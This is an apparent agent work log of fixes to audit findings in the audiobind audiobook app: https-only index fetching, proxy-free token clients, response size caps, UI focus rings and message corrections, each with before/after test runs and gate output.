- No doc change: none of `docs/*.md` describes the manual-action toasts or the waiting strip
  wording. That wording lives in `CHANGELOG.md` history only. No CHANGELOG entry or version bump,
  because this is not a release.

### Gate

Run on `b7096a2` in `/opt/data/wt-wq-audiobind-F09`. `ruff` is not on PATH here, so it was called
as `ruff`, and verify-page was given `VERIFY_PORT=18099` in-process.

`python3 -m unittest discover -s tests -q` (log `/tmp/wq-audiobind-F09-suite.log`, tail):

```
----------------------------------------------------------------------
Ran 4940 tests in 1095.815s

OK

EXIT 0
```

That is 4,940 tests, against 4,936 on F08; the difference is the four new tests.

`VERIFY_PORT=18099 python3 docs/verify-page.py` (last lines):

```
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
verify-page exit 0
```

`ruff check --select E9,F63,F7,F82 .`:

```
All checks passed!
```

Lint drift: `ruff check --statistics` gives the same result on `audiobind/web.py` at base `e3cb149`
and at `b7096a2`: 269 E501, 1 UP032, 1 UP037, 1 I001 (272 in total). The new test file is clean.

Matchbench was not run. Matching, tiering and unit selection are untouched, so AGENTS.md item 3
does not apply.

Targeted run before the suite: `python3 -m unittest tests.test_f09_queued_toast
tests.test_queue_depth tests.test_redownload_not_queued tests.test_manual_outcome` ran 45 tests
in 17.7 s, OK. The new file run against base `web.py` gave 4 tests, FAILED (failures=3).

### Needs decision

Nothing.

## audiobind-F08 — LOW AUDIT — The opt-in catalog index trusts a third-party GitHub repo, takes prereleases, and checks only a checksum from the same release

Target `pass/wq-audiobind-F08` in `/opt/data/wt-wq-audiobind-F08`, base `7e80db6`, fix commit
`8d33645`. Source `audiobind.md`. The cited lines matched at base:

- `catalog_index.py:55`: `DEFAULT_RELEASES_API` points at `api.github.com/repos/Kodestar/audiosilo-meta`.
- `catalog_index.py:588-605` (`_resolve_source`): it skipped `draft` but not `prerelease`. A
  prerelease at the top of the newest-first list was installed. The `.sha256` comes from the same
  release as the asset.
- `catalog_index.py:719-722`: the install step, which swaps in whatever passed the checksum.
- `config.py:258-284` (`_index_url`): it accepted `http://`. `_request` and the redirect handler
  also allowed plain http, refusing only an https→http downgrade.

Over plain http the checksum proves nothing. Anyone on the path can replace the asset and its
`.sha256` together.

### What changed

- `audiobind/config.py` `_index_url`: `INDEX_URL` must start with `https://`. This is checked at
  startup and again when Settings > Library saves the Index address, because the settings save uses
  the same check.
- `audiobind/catalog_index.py` `_request`: any address that is not `https` is refused before a
  request is made. This catches an `http://` override saved before this change, which never passes
  the startup check. It also catches `http` asset links inside a releases list. In both cases
  refresh fails with "the index address must be https://" and the existing index is kept.
- `_HttpsOnlyRedirects`: a redirect may only go to `https`.
- `_resolve_source`: releases with `"prerelease": true` are skipped, as drafts already were. A list
  that holds only prereleases gives "no release lists meta.sqlite.gz with its .sha256".
- `docs/configuration.md` (`INDEX_URL` row): https only, prereleases skipped. It also states that
  the checksum guards against a broken download, not against whoever controls the release.
- `tests/test_catalog_index.py`:
  - new `test_plain_http_is_refused_before_a_request`: covers `_request` and a full `refresh()`
    with an http `CONFIG.index_url`; the opener is never called.
  - new `test_a_redirect_to_plain_http_is_refused`.
  - new `test_a_prerelease_is_skipped_for_the_newest_full_release`: the list is prerelease, then
    draft, then stable. The stable release is chosen, and a prerelease-only list is refused.
  - `test_url` extended with `http://…` and `HTTP://…`.

### Fails before, passes after

I put the base source back (`git checkout HEAD -- audiobind`, with the new tests in place), then
ran `python3 -m unittest tests.test_catalog_index -q`:

```
FAIL: test_url (tests.test_catalog_index.TestConfigValues.test_url)
FAIL: test_a_prerelease_is_skipped_for_the_newest_full_release (tests.test_catalog_index.TestRefresh.test_a_prerelease_is_skipped_for_the_newest_full_release)
FAIL: test_plain_http_is_refused_before_a_request (tests.test_catalog_index.TestRefresh.test_plain_http_is_refused_before_a_request)
Ran 83 tests in 11.137s
FAILED (failures=3)
```

With the fix applied again: `Ran 83 tests in 10.928s` / `OK`. The redirect test passes at base
too, because base already refused https→http. It guards the narrower rule.

### Gate (on `8d33645`)

`python3 -m unittest discover -s tests -q` (run in the background; the tail of the output):

```
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4936 tests in 1110.332s

OK

[exited with code 0]
```

The lines above the tail are the usual log noise from watcher and qBittorrent tests (backoff,
connection refused, ResourceWarning on HTTPError). None of it is a failure.

`VERIFY_PORT=18099 python3 docs/verify-page.py`, with VERIFY_PORT set in-process via runpy. The
last lines:

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check --select E9,F63,F7,F82 .` (`~/.local/bin/ruff`, called through python3 subprocess):

```
All checks passed!
```

`ruff check --statistics .` on the whole tree: 1140 findings (1046 E501, 26 I001, 20 F401,
16 B905, 15 UP031, 4 F541, …), with 0 invalid-syntax. On the three changed Python files, base
`7e80db6` and HEAD give the same per-file counts: catalog_index.py 0/0, config.py 13/13,
test_catalog_index.py 0/0. This change adds no findings.

The match bench was not run. Matching, tiering and unit selection did not change. Only how the
index file is fetched changed.

### Needs decision

- **Authenticity of the index itself.** https protects the transport. It does not protect against
  whoever controls `Kodestar/audiosilo-meta`, or a mirror's publisher. They can still publish any
  `meta.sqlite.gz` and a matching `.sha256`. The options, each needing the owner's choice:
  1. Pin a signing key (for example minisign or ssh-keygen `-Y verify`) and verify a detached
     signature. Stdlib-only rules out a crypto library, so this means shelling out to a tool
     shipped in the image, or a new dependency. Both are hard stops.
  2. Pin the expected digest per release in audiobind's own release. This loses unattended updates.
  3. Move the default to a repo the owner controls.
  4. Keep the third-party repo as an accepted risk. The index is evidence only: one unverified
     Match-tab line, and it never changes a grade or what converts. It is still a 2 GB SQLite file
     opened by the app, though `validate()` schema-checks it first.

  Nothing was guessed here. The default repo and the checksum model are unchanged.
- **`http://` mirrors.** An owner who runs an http-only LAN mirror now gets a startup error
  (env) or a failed refresh (saved setting). This is intended. If such a mirror exists, it needs
  TLS or a decision to allow it.

# FIXES — pass/wq-audiobind-F07

## audiobind-F07 — LOW AUDIT — The row action menu (which holds Delete) has a nearly invisible keyboard focus indicator

Target `pass/wq-audiobind-F07` in `/opt/data/wt-wq-audiobind-F07`, base `7901b80`, fix commit
`3d5a93f`. Source `audiobind.md`. The cited lines matched at base. `web.py` 485-486 was the
`.ab-menu button:hover, .ab-menu button:focus-visible` rule: a `--ab-veil-05` background plus
`outline:none`. Line 110 is `--ab-surface2:#1c1d1f`, the menu's background. Line 158 is
`--ab-veil-05:rgba(255,255,255,.05)`. A focused item was a 5% white wash on a near-black panel with no
ring. The menu is arrow-key driven and holds Delete.

### What changed

- `audiobind/web.py` (STYLES): `outline:none` is gone. The shared hover/focus rule keeps its
  background and text colour. A new rule
  `.ab-menu button:focus-visible{outline:2px solid var(--ab-accent-bright);outline-offset:-2px}`
  is the same 2px accent ring used for ranges (`input[type=range]`) and selects (`.ab-fsel`). The
  ring is inset (-2px) because the items are stacked 1px apart inside the menu's 6px padding. An
  outset ring would draw over the item next to it. The same pattern is used for `.ab-rail-item` and
  `tr.urow`. The Delete item (`.ab-menu-danger`) only changes background, so it gets the ring too.
- `tests/test_ui_a1.py`: new test `TestFocusIsVisible.test_row_menu_items_show_a_focus_ring`. It
  checks that the menu ring rule exists. It also scans every STYLES rule whose selector contains
  `:focus` and fails on any `outline:none`. Before this fix, the menu rule was the only match. The
  unfocused `input[type=range]{...outline:none}` base rule is not a `:focus` selector, so the scan
  does not flag it.

### Fails before, passes after

Before the fix, the new test failed in the worktree:

```
AssertionError: '.ab-menu button:focus-visible{outline:2px solid var(--ab-accent-bright)' not found in '\n:root {...
```

A scan of base STYLES found one focus rule that removes its outline:

```
'.ab-menu button:hover, .ab-menu button:focus-visible' -> background:var(--ab-veil-05);color:var(--ab-text);
  outline:none
```

After the fix, `python3 -m unittest tests.test_ui_a1 tests.test_queue_hygiene` (the second file
covers the row menu markup) gave `Ran 78 tests in 4.669s` / `OK`.

### Gate (on `3d5a93f`)

The runner was `/tmp/wq-audiobind-F07-20261225-gate.py`. ruff is not on PATH in this sandbox, so
the runner calls `~/.local/bin/ruff`. The full log is `/tmp/wq-audiobind-F07-20261225-gate.log`.

```
HEAD 3d5a93f audiobind-F07: row action menu items show the accent focus ring

$ python3 -m unittest discover -s tests -q
Ran 4933 tests in 1093.927s

OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
...
FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0]

$ ruff check --statistics .
1046	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1140 errors.
[exit 1]
```

The test count is 4933: F06's 4932 plus this one test. There are zero `invalid-syntax` findings.
`--statistics` exits 1 only because of cosmetic drift, which is tracked and not fixed. All 13 added
lines are 106 characters or fewer, under the 110 limit, so this change adds no E501. The matchbench
did not run: no matching, tiering or unit-selection code changed.

### Needs decision

None. No browser exists in this sandbox, so nobody has looked at the rendered ring. The check is the
CSS assertion plus `verify-page.py`. A visual check on a throwaway build is optional.

# FIXES — pass/wq-audiobind-F06

## audiobind-F06 — LOW AUDIT — The ABS "could not reach" message tells every user they are behind a VPN namespace

Target `pass/wq-audiobind-F06` in `/opt/data/wt-wq-audiobind-F06`, base `6c09fcb`, fix commit
`1664045`. Source `audiobind.md`. The cited `absscan.py` lines 79-80 / 116-117 / 141-142 had moved
down by F04/F05. At base they are the `VIA_HOST` constant (88-89) and its two users: `check()`'s
connection-failure branch (133) and `request_scan()`'s (161). `docker-compose.yml` 44-50 is the VPN
section: option A `network_mode: "service:gluetun"`, option B `TRACKER_PROXY`.

### What changed

- `audiobind/absscan.py`:
  - New `UNREACHABLE` = "Check the address and port, and that Audiobookshelf is running." Every
    connection failure now ends with it.
  - New `_in_vpn_namespace()`. It returns True only when `/sys/class/net` lists an interface whose
    `type` is 65534 (ARPHRD_NONE). That is a tun device (OpenVPN, wireguard-go) or a kernel
    WireGuard interface, which option A puts in Audiobind's namespace. Option B and a plain install
    have none. A missing or unreadable `/sys` counts as no evidence, so the VPN sentence is left out.
  - New `unreachable_hint()` builds `UNREACHABLE` plus `VIA_HOST` when the tunnel is there. Both
    failure branches use it. `VIA_HOST` itself is unchanged.
  - The link type decides, never the name. My first version also matched `tun*`/`wg*` names. This
    sandbox has `tunl0`, the kernel's IPIP device (type 768), which exists whenever the ipip module
    is loaded, so that version wrongly reported a VPN. Name matching was removed.
- New `tests/test_abs_unreachable_hint.py`, 4 tests. They patch `_NET` to a temporary directory,
  `_saved`, and an opener that raises `URLError`.
  - A plain namespace (`lo`, `eth0`, `tunl0` 768, `sit0` 776, a `bonding_masters` file) gets the
    generic step from both `check()` and `request_scan()`. Neither message contains "VPN" or
    `172.17.0.1`.
  - No interface list at all is treated the same way.
  - `tun0`, `wg0` and an oddly named `vpn9`, all type 65534, each add `VIA_HOST`.
  - `VIA_HOST` still names `172.17.0.1`.
- `docs/known-issues.md`: an F06 paragraph under "A Test button that only says could not reach".

`TRACKER_PROXY` is not part of the check. The brief's example was "TRACKER_PROXY unset and …".
A container can share gluetun's namespace and still set `TRACKER_PROXY=http://127.0.0.1:8888`, and
its LAN is still blocked. The tunnel interface is the measured fact; the proxy setting is not.

### Fails before, passes after

The runner was `/tmp/audiobind-F06-before.py`. It made a `git archive HEAD` copy (base code) and
ran a probe with the opener raising `URLError`, in this sandbox's real namespace
(`eth0`, `lo`, `tunl0`: no VPN).

```
-- BEFORE (HEAD)
check(): Could not reach http://abs.local:13378. This container shares the VPN's network namespace, which blocks the LAN. For Audiobookshelf on this same NAS use http://172.17.0.1:<its port>.
request_scan(): Could not reach Audiobookshelf. This container shares the VPN's network namespace, which blocks the LAN. For Audiobookshelf on this same NAS use http://172.17.0.1:<its port>.
-- AFTER (worktree)
check(): Could not reach http://abs.local:13378. Check the address and port, and that Audiobookshelf is running.
request_scan(): Could not reach Audiobookshelf. Check the address and port, and that Audiobookshelf is running.
```

On the base copy, the new test file gives `Ran 4 tests` / `FAILED (errors=4)`. Those are
AttributeErrors on `_NET`: the hook does not exist there, so this result is weaker evidence than the
probe above.

Run after the fix, the new test file together with `test_error_remedies`, `test_abs_scan` and
`test_abs_url_credentials` gives `Ran 38 tests in 2.794s` / `OK`.

### Gate, run on `1664045`

Runner: `/tmp/audiobind-F06-gate.py`, outside the worktree. `VERIFY_PORT` was set in the child's env.

```
$ python3 -m unittest discover -s tests -q
----------------------------------------------------------------------
Ran 4932 tests in 1096.398s

OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0]

$ ruff check audiobind/absscan.py tests/test_abs_unreachable_hint.py
All checks passed!
[exit 0]
```

The suite count is 4932, which is 4928 at F05 plus the 4 new tests. verify-page printed
`watcher test (tracker) failed: AssertionError` on stderr again. As in F04/F05, that is the page
check's fake watcher being logged, not a check failure. `ruff check --statistics .` reports 1140 in
total and no invalid-syntax. The two changed Python files are clean.

### Needs decision

- **The Settings tile hint makes the same claim, statically.** At `audiobind/web.py` ~9076 the
  `abs_url` hint says "Audiobind sits inside the VPN container, whose firewall blocks the LAN". It
  also uses `http://172.17.0.1:13378` as the placeholder, and every install sees both. These are
  outside the cited lines, and page/golden tests check this copy, so I did not change them. Two
  options for the owner: make the hint conditional on the same `_in_vpn_namespace()`, or reword it
  as "if Audiobind shares a VPN container's network …".
- Detection assumes the VPN is a tun or WireGuard interface. A VPN sidecar that tunnels some other
  way (for example a SOCKS-only client with no tun device) will not get the VPN sentence. Such a
  user still gets "Check the address and port …", which is no longer wrong, only less specific.

# FIXES — pass/wq-audiobind-F05

## audiobind-F05 — LOW AUDIT — The Hardcover bearer token goes through plain `urlopen` (redirects followed with Authorization, env proxies honoured)

Target `pass/wq-audiobind-F05` in `/opt/data/wt-wq-audiobind-F05`, base `8b061ba`, fix commit
`f7aa916`. Source `audiobind.md`. Cited: `audiobind/hardcover.py` 91-103 and `audiobind/absscan.py`
25-28. Both resolve at base to each module's `_opener = urllib.request.build_opener(...)` and, in
hardcover, the `_transport` that uses it.

### What was already fixed, and what was not

The finding has two halves. The **redirect** half had already landed before this pass. Hardcover's
fix was 2026-12-23-matching-6 and ABS's was AUDIT-TOP5-4. Both openers were built with
`SameOriginRedirects`, and `tests/test_hardcover_redirect.py` and
`tests/test_audit_top5_abs_redirect.py` cover it. I did not touch it.

The **env-proxy** half was still open. `build_opener` adds a default `ProxyHandler()` unless one is
passed. That handler reads `HTTP_PROXY` / `HTTPS_PROXY` / `ALL_PROXY` when the module is imported.
So any proxy set in the container's environment received every Hardcover and ABS request, `Bearer`
token included. ABS is usually plain `http://` on the LAN, so such a proxy would see the ABS token
in clear text.

### What changed

- `audiobind/hardcover.py` and `audiobind/absscan.py`: `_opener` is now
  `urllib.request.build_opener(SameOriginRedirects, urllib.request.ProxyHandler({}))`. This is the
  shape the brief expects. It means no proxy at all for these two token clients; tracker traffic
  keeps its explicit `TRACKER_PROXY` route through `tracker_route.build_opener`, unchanged. Each
  line has a comment.
- `docs/configuration.md` (end of "Hardcover evidence"): a paragraph saying that both clients
  connect directly, ignore env proxies, and refuse cross-origin redirects.
- New `tests/test_token_clients_no_env_proxy.py`, 2 tests. Each starts a fresh interpreter, because
  the env proxies are captured at import. In it, `http_proxy`/`https_proxy`/`all_proxy` point at a
  local recorder and `no_proxy` is cleared. Then it sends one Hardcover POST, or one ABS
  `/api/libraries` GET, to a second local server. Each test asserts that the proxy saw nothing and
  that the API saw exactly one request carrying `Bearer <token>`.

### Test fails before, passes after

The base openers came from `git checkout HEAD~1 -- audiobind/hardcover.py audiobind/absscan.py`.
After the run the files were restored with `git checkout HEAD -- …`.

```
== BEFORE (base openers)
FAIL: test_audiobookshelf_ignores_env_proxies (...)
AssertionError: Lists differ: [['GET', 'http://127.0.0.1:37613/api/libra[40 chars]90']] != []
FAIL: test_hardcover_ignores_env_proxies (...)
AssertionError: Lists differ: [['POST', 'http://127.0.0.1:35291/v1/graph[38 chars]90']] != []
Ran 2 tests in 0.510s
FAILED (failures=2)
== AFTER (fix)
Ran 2 tests in 0.495s

OK
```

At base, the proxy received the full request with the token (`…90` is the token's tail).

Related files together (`test_token_clients_no_env_proxy`, `test_hardcover_redirect`,
`test_hardcover`, `test_abs_scan`): `Ran 70 tests in 7.304s` / `OK`.

### Gate, run on `f7aa916`

Runner: `.f05-gate.py`, untracked in the worktree and deleted after the pass. `VERIFY_PORT` was set
in the child's env.

```
$ python3 -m unittest discover -s tests -q          (rc=0, 1105 s)
----------------------------------------------------------------------
Ran 4928 tests in 1103.418s

OK
$ VERIFY_PORT=18099 python3 docs/verify-page.py     (rc=0)
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
$ ruff check --select E9,F63,F7,F82 .               (rc=0)
All checks passed!
```

verify-page again printed `watcher test (tracker) failed: AssertionError` on stderr. As in F04, that
is the logged warning from `web.py:15550` for the page check's fake watcher. It is not a check
failure.

`ruff check --statistics .`: 1046 E501, 26 I001, 20 F401, 16 B905, 4 F541, and no invalid-syntax. That
matches F04's numbers. Across the changed files, the only findings are the 3 E501 lines in
`hardcover.py` that are also in the base copy (now 2 lines further down). The new test file is
clean.

### Needs decision

- **Behaviour change for anyone who reaches the internet only through an env proxy.** A container
  that relied on `HTTPS_PROXY` to reach `api.hardcover.app` will now get "Hardcover could not be
  asked (unreachable)". The same goes for an ABS that is reachable only through a proxy. The brief
  names `ProxyHandler({})`, so I implemented that. For Hardcover the risk was smaller than for ABS:
  `API_URL` is https, so an env proxy only sees a CONNECT tunnel, not the token. If the owner wants
  an opt-in proxy for these clients, that needs an explicit setting, like `TRACKER_PROXY`. I did not
  add one.
- Other clients still use env proxies through the default handler: `catalog.py`
  (`_json_opener` / `_image_opener`), `catalog_index.py`, and the download clients under
  `clients/`. The download clients carry the qBittorrent/Deluge credentials. They are outside this
  finding's cited lines, so I left them alone.

# FIXES — pass/wq-audiobind-F04

## audiobind-F04 — LOW AUDIT — The Audiobookshelf client reads response bodies without a size cap

Target `pass/wq-audiobind-F04` in `/opt/data/wt-wq-audiobind-F04`, base `2870f01`, fix commit
`cdf8879`. Source `audiobind.md`. `audiobind/absscan.py` `_call` (the cited lines 53-54, now 61-62)
did `body = response.read()` on whatever the configured or typed address answered. That address
comes from the owner or from an API caller of `/api/abs/test`. `audiobind/catalog.py:334`
(`MAX_BODY`, cited as line 343) is the existing capped pattern, and it was already correct.

### The problem, at base

A wrong ABS address that points at a large file or an endless stream was read whole into memory by
the Test button or by the post-publish scan. The only limit was the 5 s timeout, and that timeout
applies to each socket read, not to the total size.

### What changed

- `audiobind/absscan.py`: new module constant `MAX_BODY = 2 * 1024 * 1024`. `_call` now reads
  `response.read(MAX_BODY + 1)` and treats a body longer than `MAX_BODY` like an empty or
  non-JSON one (`None`): it is not an Audiobookshelf answer. The Test button then says "That address
  answered, but not with an Audiobookshelf library list…". `request_scan` treats it as no
  libraries. No other path changed.
- `tests/test_abs_scan.py` `TestButtonResponseShapeTests`, two new tests:
  - `test_an_oversize_answer_is_not_read_whole_and_is_not_success` sends a valid library list
    padded to over 3 MiB. It must not connect, and every `read()` must be given a size of at most
    `MAX_BODY + 1`.
  - `test_an_answer_at_the_cap_is_still_read` checks that a valid list of exactly `MAX_BODY` bytes
    still connects.
- No doc change: no doc describes the ABS client's read limits.

### Test fails before, passes after

The runner `/tmp/wq-audiobind-F04-before-after.py` swaps in `HEAD~1`'s `absscan.py`, runs
`tests.test_abs_scan`, then restores the fix:

```
== BEFORE (HEAD absscan.py): rc=1
ERROR: test_an_answer_at_the_cap_is_still_read (... MAX_BODY did not exist yet)
FAIL: test_an_oversize_answer_is_not_read_whole_and_is_not_success (base read it all and said Connected)
Ran 19 tests in 2.144s
FAILED (failures=1, errors=1)
== AFTER (fix): rc=0
Ran 19 tests in 2.144s
OK
```

All ABS test files together (`test_abs_scan`, `test_abs_token_binding`, `test_abs_url_credentials`,
`test_audit_top5_abs_redirect`, `test_audit_top5_abs_scan_order`): `Ran 44 tests in 8.090s` / `OK`.

### Gate, run on `cdf8879`

```
$ ruff check --select E9,F63,F7,F82 .        (runner /tmp/wq-audiobind-F04-gate-rest.py)
All checks passed!
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
$ python3 -m unittest discover -s tests -q
Ran 4926 tests in 1134.882s

OK
```

verify-page also printed `watcher test (tracker) failed: AssertionError` on stderr. That is the
logged warning from `web.py:15550` when the page check exercises its fake `tracker.example`
watcher. It is not ABS code and is not a check failure.

`ruff check --statistics .`: 1046 E501, 26 I001, 20 F401, 16 B905, 4 F541, and no invalid-syntax.
E501 is under the 1132 baseline. The diff adds no line over 110 characters.

### Needs decision

None. The 2 MiB ceiling is the brief's suggested value. A real ABS `/api/libraries` answer is a few
KB, so it has plenty of headroom.

## audiobind-F03 — LOW AUDIT — Every request (static assets included) runs a credentials SELECT under the global State lock

Target `pass/wq-audiobind-F03` in `/opt/data/wt-wq-audiobind-F03`, base `7aef7c7`, fix commit
`4fbafe7`. Source `audiobind.md`. I checked the cited `audiobind/web.py` lines against base, and
they match. `Handler._auth_status` called `self.state.get_credentials()` before its
`if path in ASSETS: return 0`. The cited `state.py` 2213-2218 had drifted: `get_credentials` is at
`audiobind/state.py:2245`. It runs a `SELECT … FROM credentials` inside `with self._lock`.

### The problem, at base

Every hashed `/assets/…` stylesheet and script request took the global State lock and read the
credentials row, then threw the result away, because assets are public. A page load fetches 3-4 of
them. Each one waited behind any long State write, such as a scan or conversion bookkeeping.

### What changed

- `audiobind/web.py` `_auth_status`: the `ASSETS` short-circuit is now the first statement. It sits
  before `clean = …` and `creds = self.state.get_credentials()`. Nothing else moved. Every non-asset
  path still reads the credentials row on each request, so a password change or account reset
  still takes effect at once.
- `tests/test_p4_assets.py`: new `AssetAuthNoLockTests`, with two tests:
  - `test_an_asset_is_allowed_without_reading_the_credentials` runs every path in `web.ASSETS`
    against a mock State whose `get_credentials` raises. Each must return 0, with no call.
  - `test_a_non_asset_still_reads_the_credentials` checks that `/` with no account and no
    AUTH_TOKEN still reads the row once and returns `SETUP_NEEDED`.
- No doc change: no doc describes the order of the auth checks.

### Test fails before, passes after

Base `web.py` (`HEAD~1`) with the new test, run on a `git archive` copy in
`/tmp/wq-audiobind-F03-before-copy` (runner `/tmp/wq-audiobind-F03-2026-12-25-before.py`):

```
  File "/tmp/wq-audiobind-F03-before-copy/audiobind/web.py", line 13617, in _auth_status
    creds = self.state.get_credentials()
AssertionError: credentials read for a static asset
Ran 2 tests in 0.002s
FAILED (failures=1)
```

With the fix: `python3 -m unittest tests.test_p4_assets` gives `Ran 20 tests in 7.373s` / `OK`.

### Gate, run on `4fbafe7`

The runner `/tmp/wq-audiobind-F03-2026-12-25-gate.py` runs the brief's three commands in this
worktree, with VERIFY_PORT=18099 set in the child environment. Full log:
`/tmp/wq-audiobind-F03-gate.log`.

```
HEAD 4fbafe7 audiobind-F03: decide static assets before the credentials read in _auth_status
===== ruff: ruff check --select E9,F63,F7,F82 .
All checks passed!
===== ruff exit=0
===== verify-page: python3 docs/verify-page.py
FAILURES: none
===== verify-page exit=0
===== suite: python3 -m unittest discover -s tests -q
Ran 4924 tests in 1097.484s

OK
===== suite exit=0
```

4924 = the previous branch's 4922 + the 2 new tests. Matchbench was not run: matching, tiering and
unit selection are untouched.

### Needs decision (owner)

- **The credentials-row cache (the finding's "optionally cache") is not implemented.** `/cover`,
  pages and the API still do one locked SELECT per request, because they need `creds.version` to
  check the session. A cache would have to be cleared on every credentials write: password change,
  username change, reset and setup. If one of those writes were missed, a revoked session or
  password would keep working. That trade-off is the owner's call, so only the safe part, the
  asset reorder, is in this pass.

## 2026-12-24-support-14 — LOW NIT — The IP updater overstates the wait at exact minute boundaries

Target `pass/wq-2026-12-24-support-14` in `/opt/data/wt-wq-2026-12-24-support-14`, base `106517f`,
fix commit `ef52dc9`. Source `review-2026-12-24-support-08b374b.md`. The cited lines
(`audiobind/ipupdate.py` 80-86) were checked at base and the evidence text matches.

### The problem, at base

`decide()` worked out the refusal's wait as `int((MIN_INTERVAL - age) // 60) + 1`. That adds a
minute whenever the remaining seconds are an exact multiple of 60. At exactly 59 min (`age` 3540 s,
60 s left) the message said "wait 2 min", but the update is allowed after one.

### What changed

- `audiobind/ipupdate.py`: `wait = math.ceil((MIN_INTERVAL - age) / 60)`, plus `import math`.
  The remaining time is always above 0 on this branch (`age < MIN_INTERVAL`), so the wait is never
  0 min. Nothing else changed: the refusal rule, the "changed N min ago" text and MIN_INTERVAL are
  as they were.
- `tests/test_ipupdate.py`: new test
  `TestDecide.test_wait_rounds_the_remaining_seconds_up_to_whole_minutes`. It covers ages of
  3540 s → 1 min, 3599 s → 1, 3539 s → 2, 3480 s → 2, 1 s → 60, 0.5 s → 60 and 1800 s → 30.
- No doc change: `docs/ip-updater.md` does not quote the wait text.

### Test fails before, passes after

With the code change reverted (test kept):

```
AssertionError: '(wait 1 min)' not found in 'the allowed IP was changed 59 min ago - at most one change an hour (wait 2 min)' : 3540
Ran 1 test in 0.001s
FAILED (failures=1)
```

With the fix: `python3 -m unittest tests.test_ipupdate` → `Ran 63 tests in 3.539s` / `OK`.

### Gate, run on `ef52dc9`

Run by `/tmp/gate_wq-2026-12-24-support-14.py`, a runner that executes the brief's three commands
in this worktree, with VERIFY_PORT=18099 set in the child environment. Full log:
`/tmp/gate_wq-2026-12-24-support-14.log`.

```
===== suite: python3 -m unittest discover -s tests -q
Ran 4922 tests in 1088.281s

OK
===== exit 0

===== verify-page: python3 docs/verify-page.py   (VERIFY_PORT=18099)
...
FAILURES: none
===== exit 0

===== ruff: ruff check --select E9,F63,F7,F82 .
All checks passed!
===== exit 0
```

The suite's run includes the match bench, which printed `GATE: PASS` with a baseline of
`0 decision change(s), 0 regression(s)`. No matching code was touched.

`ruff check --statistics .` (AGENTS.md DoD 4): 0 invalid-syntax. E501 is 1046, below the
1132 baseline. The fix line is shorter than the line it replaces and the new test lines are under
110 columns.

### Needs decision

Nothing.

---

# FIXES — pass/wq-audiobind-F01

## audiobind-F01 — MED AUDIT — A queued "Use this ASIN" decision lives only in memory and can be silently lost

Target `pass/wq-audiobind-F01` in `/opt/data/wt-wq-audiobind-F01`, base `59568b4`, fix commit
`44cf21a`. Source `audiobind.md`. Cited lines checked at base: `web.py:12321-12322` (the pin and
lock written inside `_launch_manual`'s worker) and `web.py:12136` (the waiting list's in-memory
`(rel, action, start, token)` entries).

### The problem, at base

When every manual slot was busy, `_handle_unit_action` put a `set_asin` request on
`MANUAL_QUEUE` and answered `200 {"queued": true}`. The chosen ASIN lived only in the
`start_later` closure. `set_asin_override` + `lock_fields({"asin"})` ran only once the worker
started. So the owner's decision on an ambiguous match was lost, with no message, if:

- the service restarted while the request waited (the waiting list is process memory);
- the drainer's start failed (`WriterBusy`: logged only, nobody left to answer); or
- a delete or audit claim won the book first (`start_later` dropped it with a log line).

### What changed

- `audiobind/web.py`, `_handle_unit_action`: on the `"queued"` verdict, a `set_asin` now writes
  `state.set_asin_override(rel, asin)` and `state.lock_fields(rel, {"asin"})` on the request
  thread, before the answer is sent. The worker still writes both again under
  `state.unit_writer(rel)` when it starts (no change there). If the write fails, it is logged
  and the request stays queued, which is the base behaviour. The immediate-start path is
  unchanged: its worker writes under the writer before answering, and a `WriterBusy` there
  is a 409 the person sees.
- Refusals (409 already waiting / encoding, 429 list full, 503 no worker) still save nothing.
  The write comes after admission on purpose, so a refused request never pins an edition.
- `state.save()` never touches `asin_override`, so a scan saving the row cannot overwrite a
  pin written outside the book's writer.
- `docs/known-issues.md`, "Accepted: a restart drops the waiting list": notes that Use this
  ASIN is the exception. The pin is kept, the re-check is dropped, and the next audit of
  that book uses the pin.
- `tests/test_manual_bounds.py`: two new live-server tests.
  - `test_queued_set_asin_is_saved_before_it_starts`: one slot, held by a gated retry. A
    `set_asin` on another book is queued, and the pin and lock are in the DB at once. They are
    still there after `MANUAL_QUEUE.reset()` (the waiting list dropped, as on a restart), and
    the action never ran.
  - `test_set_asin_refused_when_the_waiting_list_is_full_and_not_saved`: capacity 0 → 429,
    no pin and no lock.

### Fail before, pass after

The new tests against base `web.py` (fix held in a temporary commit, base file checked out,
then restored with `git reset --soft`):

```
FAIL: test_queued_set_asin_is_saved_before_it_starts (tests.test_manual_bounds.ManualBoundsLive.test_queued_set_asin_is_saved_before_it_starts)
AssertionError: '' != 'B005EHN61O'
Ran 14 tests in 5.937s
FAILED (failures=1)
```

With the fix: `python3 -m unittest tests.test_manual_bounds -q` → `Ran 14 tests in 5.997s` / `OK`.
The tests that read `docs/known-issues.md`, plus manual bounds, on `44cf21a`:

```
$ python3 -m unittest tests.test_docs_links tests.test_runtime_rank tests.test_title_format_token tests.test_manual_bounds -q
Ran 71 tests in 7.060s
